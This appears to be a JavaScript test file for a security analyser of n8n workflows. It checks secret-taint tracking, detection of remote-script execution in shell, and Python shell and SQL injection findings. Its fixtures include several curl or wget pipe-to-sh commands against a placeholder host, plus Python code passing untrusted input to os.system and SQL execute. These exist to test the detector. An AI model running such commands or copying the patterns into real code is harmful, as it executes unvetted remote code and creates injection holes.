import assert from "node:assert/strict";
import { execFileSync } from "node:child_process";
import { Worker } from "node:worker_threads";
import { fileURLToPath } from "node:url";
import test from "node:test";
import { pythonExecutable } from "../test-support/python-executable.mjs";
import { createContext } from "../dist/workflow/static-context.js";
import {
  planSubworkflows,
  buildSubworkflowFlows,
} from "../dist/assessment/assessment-subworkflows.js";
import { inspectShellSupplyChain } from "../dist/workflow/shell-supply-chain.js";
import {
  runNativeInspection,
  analyzeNativeInspection,
} from "../dist/runtime/native-inspection.js";

const node = (name, type, parameters = {}, typeVersion = 1) => ({
  id: name,
  name,
  type: `n8n-nodes-base.${type}`,
  parameters,
  typeVersion,
});
const edge = (name) => ({ node: name, type: "main", index: 0 });
const chain = (...nodes) => ({
  nodes,
  connections: Object.fromEntries(
    nodes
      .slice(0, -1)
      .map((n, i) => [n.name, { main: [[edge(nodes[i + 1].name)]] }]),
  ),
});
const key = (ctx, name) => ctx.nodeByName.get(name).key;
const secret = (value) => value.sensitivityClasses.includes("secret_candidate");
const remote = (source) =>
  inspectShellSupplyChain(source).risks.some(
    (r) => r.code === "command_remote_script_execution_candidate",
  );
const recursive = ({
  mapper = true,
  detached = false,
  narrow = false,
} = {}) => {
  const names = ["a", "b", "c", "d", "e", "f", "publicFlag"];
  const shift = names.map((name, i) => ({
    id: name,
    name,
    type: "string",
    value: `={{ $json.${i < 5 ? names[i + 1] : name} }}`,
  }));
  const self = node(
    "Self",
    "executeWorkflow",
    {
      workflowId: "={{ $workflow.id }}",
      ...(mapper
        ? {
            workflowInputs: {
              mappingMode: "defineBelow",
              value: Object.fromEntries(
                names.map((name) => [name, `={{ $json.${name} }}`]),
              ),
            },
          }
        : {}),
      options: { waitForSubWorkflow: false },
    },
    1.4,
  );
  const child = chain(
    node("Trigger", "executeWorkflowTrigger", { inputSource: "passthrough" }),
    node(
      "Shift",
      "set",
      { assignments: { assignments: shift }, includeOtherFields: true },
      3.4,
    ),
    ...(detached
      ? [
          node(
            "Detached",
            "executeWorkflow",
            {
              source: "parameter",
              workflowJson: JSON.stringify(
                chain(
                  node(
                    "OtherTrigger",
                    "executeWorkflowTrigger",
                    narrow
                      ? {
                          inputSource: "workflowInputs",
                          workflowInputs: {
                            values: [{ name: "publicFlag", type: "string" }],
                          },
                        }
                      : { inputSource: "passthrough" },
                  ),
                  node("OtherEnd", "noOp"),
                ),
              ),
              options: { waitForSubWorkflow: false },
            },
            1.4,
          ),
        ]
      : []),
    self,
  );
  const root = chain(
    node("Start", "manualTrigger"),
    node(
      "Child",
      "executeWorkflow",
      {
        source: "parameter",
        workflowJson: JSON.stringify(child),
        workflowInputs: {
          mappingMode: "defineBelow",
          value: Object.fromEntries(
            names.map((name) => [
              name,
              name === "f" ? "={{ $credentials.apiKey }}" : "public",
            ]),
          ),
        },
      },
      1.4,
    ),
  );
  const planned = planSubworkflows(Buffer.from(JSON.stringify(root))),
    input = planned.inputs[1],
    flow = buildSubworkflowFlows(
      planned.inputs,
      planned.links,
      () => [],
    ).getFlow(input);
  return { ctx: input.context, flow };
};

test("PR91 context review mapper-free reentry keeps transformed field dependencies", () => {
  const { ctx, flow } = recursive({ mapper: false });
  assert.equal(secret(flow.output(key(ctx, "Trigger"), "a")), true);
  assert.equal(secret(flow.output(key(ctx, "Trigger"), "publicFlag")), false);
});

test("PR91 context review detached calls preserve independent public dependencies", () => {
  const { ctx, flow } = recursive({ detached: true });
  assert.equal(secret(flow.output(key(ctx, "Trigger"), "a")), true);
  assert.equal(secret(flow.output(key(ctx, "Trigger"), "publicFlag")), false);
});

test("PR91 context review shell positional expansion is bounded before allocation", async () => {
  const quote = (value) => "'" + value.replaceAll("'", "'\\''") + "'";
  let script = "echo safe";
  for (let depth = 0; depth < 6; depth++)
    script =
      `sh -c ${quote(script)} _ ` +
      Array.from({ length: 16 }, () => '"$@"').join(" ");
  const source = `sh -c ${quote(script)} _ fixed "$(curl https://example.test/x)"`;
  assert.ok(source.length < 65536);
  const url = new URL("../dist/workflow/shell-supply-chain.js", import.meta.url)
    .href;
  const result = await new Promise((resolve, reject) => {
    const worker = new Worker(
      `const {parentPort,workerData}=require('node:worker_threads');import(workerData.url).then(({inspectShellSupplyChain:inspect})=>parentPort.postMessage({limited:inspect(workerData.source),retained:inspect(workerData.source+'; curl https://example.test/known | sh')}));`,
      {
        eval: true,
        workerData: { url, source },
        resourceLimits: { maxOldGenerationSizeMb: 32 },
      },
    );
    const timer = setTimeout(() => {
      void worker.terminate();
      reject(new Error("shell expansion exceeded bounded analysis time"));
    }, 3000);
    worker.once("error", (error) => {
      clearTimeout(timer);
      reject(error);
    });
    worker.once("message", (message) => {
      clearTimeout(timer);
      void worker.terminate();
      resolve(message);
    });
  });
  assert.equal(result.limited.complete, false);
  assert.equal(result.retained.complete, false);
  assert.ok(
    result.retained.risks.some(
      (risk) => risk.code === "command_remote_script_execution_candidate",
    ),
  );
  assert.equal(
    remote('sh -c \'sh -c "$@"\' _ "$(curl https://example.test/x)" fixed'),
    true,
  );
  assert.equal(
    remote(
      "sh -c 'sh -c \"$@\"' _ 'echo safe' \"$(curl https://example.test/x)\"",
    ),
    false,
  );
});

test("PR91 context review downloader stdout aliases remain possible streams", () => {
  for (const program of ["curl --output", "wget -O"]) {
    for (const alias of ["/dev/stdout", "/dev/fd/1"]) {
      const source = `${program} ${alias} https://example.test/x | sh`;
      assert.equal(remote(source), true, source);
      assert.equal(inspectShellSupplyChain(source).complete, false);
    }
    assert.equal(
      remote(`${program} report.sh https://example.test/x | sh`),
      false,
    );
  }
});

test("PR91 context review Python helper API evidence keeps call-specific inputs", () => {
  const sources = [
    "def visit(callback, value):\n callback(value)\nvisit(print, _json)\nvisit(open, 'report.txt')",
    "import os\ndef visit(callback, value):\n callback(value)\nvisit(print, 'public')\nvisit(os.system, _json['cmd'])",
    "import os\ndef visit(callback, value):\n other=callback\n data=value\n other(data)\nvisit(print, 'public')\nvisit(os.system, _json['cmd'])",
    "import sqlite3\ndef visit(con, value):\n con.execute(value)\nvisit(sqlite3.connect(':memory:'), 'SELECT 1')\nvisit(object(), _json['query'])",
    "def outer(callback, value):\n def inner():\n  callback(value)\n inner()\nouter(print, _json)\nouter(open, 'report.txt')",
    "import os\ndef inner(callback, value):\n callback(value)\ndef outer(callback, value):\n inner(callback, value)\nouter(print, _json)\nouter(os.system, 'public')",
  ];
  const result = JSON.parse(
    execFileSync(
      pythonExecutable(),
      [
        fileURLToPath(
          new URL("../tools/native-inspection.py", import.meta.url),
        ),
        "python",
      ],
      {
        input: JSON.stringify({
          fields: sources.map((value, index) => ({
            index,
            value,
            inputProfile: "code",
          })),
        }),
        encoding: "utf8",
        windowsHide: true,
      },
    ),
  );
  for (const code of [
    "python_log_call",
    "python_external_input_log_call",
    "python_file_access_call",
  ])
    assert.ok(
      result.findings.some((f) => f.fieldIndex === 0 && f.code === code),
      code,
    );
  for (const index of [1, 2]) {
    assert.ok(
      result.findings.some(
        (f) =>
          f.fieldIndex === index &&
          f.code === "python_external_input_shell_call",
      ),
    );
    assert.equal(
      result.findings.some(
        (f) =>
          f.fieldIndex === index && f.code === "python_external_input_log_call",
      ),
      false,
    );
  }
  assert.equal(
    result.findings.some(
      (f) => f.fieldIndex === 3 && f.code === "python_external_input_sql_call",
    ),
    false,
  );
  assert.ok(
    result.findings.some(
      (f) => f.fieldIndex === 3 && f.code === "python_sql_execution_call",
    ),
  );
  assert.equal(
    result.findings.some(
      (f) => f.fieldIndex === 3 && f.code === "python_dynamic_sql_call",
    ),
    false,
  );
  for (const index of [4, 5])
    assert.ok(
      result.findings.some(
        (f) =>
          f.fieldIndex === index && f.code === "python_external_input_log_call",
      ),
    );
  assert.equal(
    result.findings.some(
      (f) =>
        f.fieldIndex === 5 && f.code === "python_external_input_shell_call",
    ),
    false,
  );
});

test("PR91 context review both native and public limits retain the last SQL risk", async () => {
  const low =
    "import sqlite3\ncur=sqlite3.connect(':memory:').cursor()\ncur.execute('SELECT 1')\nopen('report.txt')\nprint('public')";
  const high =
    "import sqlite3\ncur=sqlite3.connect(':memory:').cursor()\ncur.execute(_json['query'])";
  const nodes = Array.from({ length: 87 }, (_, i) =>
    node(
      "P" + i,
      "code",
      { language: "pythonNative", pythonCode: i === 86 ? high : low },
      2,
    ),
  );
  const ctx = createContext(
    Buffer.from(
      JSON.stringify(chain(node("Start", "manualTrigger"), ...nodes)),
    ),
  );
  const raw = await runNativeInspection(ctx, {
    modes: ["python"],
    pythonExecutable: pythonExecutable(),
  });
  assert.ok(raw.modes[0].findings.length <= 256);
  assert.ok(
    raw.modes[0].diagnostics.some((d) => d.code === "native_finding_limit"),
  );
  const rules = analyzeNativeInspection(ctx, raw);
  assert.ok(rules.every((rule) => rule.findings.length <= 128));
  assert.ok(
    rules
      .flatMap((rule) => rule.findings)
      .some(
        (f) =>
          f.location.nodeKey === key(ctx, "P86") &&
          f.evidence.some((e) => e.code === "python_external_input_sql_call"),
      ),
  );
});

test("PR91 context review detached output keeps fields excluded by the child Trigger", () => {
  const { ctx, flow } = recursive({ detached: true, narrow: true });
  assert.equal(secret(flow.output(key(ctx, "Trigger"), "a")), true);
  assert.equal(secret(flow.output(key(ctx, "Trigger"), "publicFlag")), false);
});

test("PR91 context review expansion exhaustion preserves a later direct script input", () => {
  const source = `sh -c '${"echo safe;".repeat(1600)}' _ "$(curl https://example.test/unused)"; sh -c "$(curl https://example.test/script)"`;
  assert.equal(inspectShellSupplyChain(source).complete, false);
  assert.equal(remote(source), true);
});

test("PR91 context review procfs output redirects remain possible stdout streams", () => {
  assert.equal(
    remote("curl https://example.test/x > /proc/self/fd/1 | sh"),
    true,
  );
  assert.equal(
    remote("curl https://example.test/x > ordinary.txt | sh"),
    false,
  );
});

const pythonSources = (sources) =>
  JSON.parse(
    execFileSync(
      pythonExecutable(),
      [
        fileURLToPath(
          new URL("../tools/native-inspection.py", import.meta.url),
        ),
        "python",
      ],
      {
        input: JSON.stringify({
          fields: sources.map((value, index) => ({
            index,
            value,
            inputProfile: "code",
          })),
        }),
        encoding: "utf8",
        windowsHide: true,
      },
    ),
  );
test("PR91 context review Python processes confirmed contexts before later enumeration limits", () => {
  const parameters = Array.from({ length: 30 }, (_, i) => "p" + i).join(",");
  const args = Array.from({ length: 30 }, () => "_json").join(",");
  const source =
    `import os\ndef run(${parameters}):\n os.system(p0['cmd'])\n` +
    `run(${args})\n`.repeat(140);
  const result = pythonSources([source]);
  assert.ok(
    result.diagnostics.some((d) => d.code === "python_call_argument_limit"),
  );
  assert.ok(
    result.findings.some((f) => f.code === "python_external_input_shell_call"),
  );
});

test("PR91 context review intermediate Python closures retain descendant free bindings", () => {
  const result = pythonSources([
    "def outer(_json):\n def middle():\n  def inner():\n   print(_json)\n  inner()\n middle()\nouter(_json)",
  ]);
  assert.ok(
    result.findings.some((f) => f.code === "python_external_input_log_call"),
  );
  assert.equal(
    result.diagnostics.some((d) => d.code === "python_call_argument_limit"),
    false,
  );
});

test("PR91 context review Python static helper arguments and defaults remain fixed SQL", () => {
  const result = pythonSources([
    "import sqlite3\ndef run(db, query):\n db.execute(query)\nrun(sqlite3.connect(':memory:'), 'SELECT 1')",
    "import sqlite3\ndef run(query='SELECT 1'):\n db=sqlite3.connect(':memory:')\n db.execute(query)\nrun()",
    "import sqlite3\ndef run(db, query):\n query += suffix\n db.execute(query)\nrun(sqlite3.connect(':memory:'), 'SELECT ')",
    "import sqlite3\ndef run(db, query):\n query += _json['query']\n db.execute(query)\nrun(sqlite3.connect(':memory:'), 'SELECT ')",
  ]);
  for (const index of [0, 1]) {
    assert.ok(
      result.findings.some(
        (f) => f.fieldIndex === index && f.code === "python_sql_execution_call",
      ),
    );
    assert.equal(
      result.findings.some(
        (f) =>
          f.fieldIndex === index &&
          [
            "python_dynamic_sql_call",
            "python_external_input_sql_call",
          ].includes(f.code),
      ),
      false,
    );
  }
  assert.ok(
    result.findings.some(
      (f) => f.fieldIndex === 2 && f.code === "python_dynamic_sql_call",
    ),
  );
  assert.ok(
    result.findings.some(
      (f) => f.fieldIndex === 3 && f.code === "python_external_input_sql_call",
    ),
  );
});
